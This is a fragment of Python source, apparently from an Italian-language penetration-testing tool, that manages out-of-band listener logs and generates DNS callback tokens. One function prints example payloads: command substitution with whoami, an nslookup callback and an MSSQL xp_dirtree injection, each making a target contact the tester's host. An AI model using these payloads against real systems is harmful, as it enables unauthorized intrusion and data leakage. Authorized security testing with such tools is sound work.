    for stype in _CATCH_TYPES:
        if stype in _catch_servers:
            info = _catch_servers[stype]
            n = len(info["logs"])
            lines.append(f"    \033[92m●\033[0m {stype.upper():<5s}  "
                         f"porta \033[96m{info['port']}\033[0m  "
                         f"({n} {'evento' if n == 1 else 'eventi'})")
    lines.append("")
    return "\n".join(lines)


def catch_logs(server_type: str | None = None) -> list[dict]:
    with _catch_lock:
        if server_type and server_type.lower() in _catch_servers:
            return list(_catch_servers[server_type.lower()]["logs"])
        all_logs = []
        for info in _catch_servers.values():
            all_logs.extend(info["logs"])
        all_logs.sort(key=lambda e: e["n"])
        return all_logs


def catch_clear_logs(server_type: str = "all") -> str:
    with _catch_lock:
        if server_type.lower() == "all":
            for info in _catch_servers.values():
                info["logs"].clear()
            return "Log di tutti i listener svuotati."
        st = server_type.lower()
        if st in _catch_servers:
            _catch_servers[st]["logs"].clear()
            return f"Log {st.upper()} svuotati."
    return f"Nessun listener {server_type.upper()} attivo."


def catch_dns_token() -> str:
    token = os.urandom(3).hex()
    _catch_tokens.append(token)
    lhost = _lhost or get_default_ip()
    return (f"\n  Token: \033[92m{token}\033[0m\n"
            f"\n  Payload di esempio:\n"
            f"  \033[96m$(whoami).{token}.{lhost}\033[0m\n"
            f"  \033[96mnslookup {token}.{lhost} {lhost}\033[0m\n"
            f"  \033[96m'; EXEC master..xp_dirtree "
            f"'\\\\{token}.{lhost}\\x'--\033[0m\n")
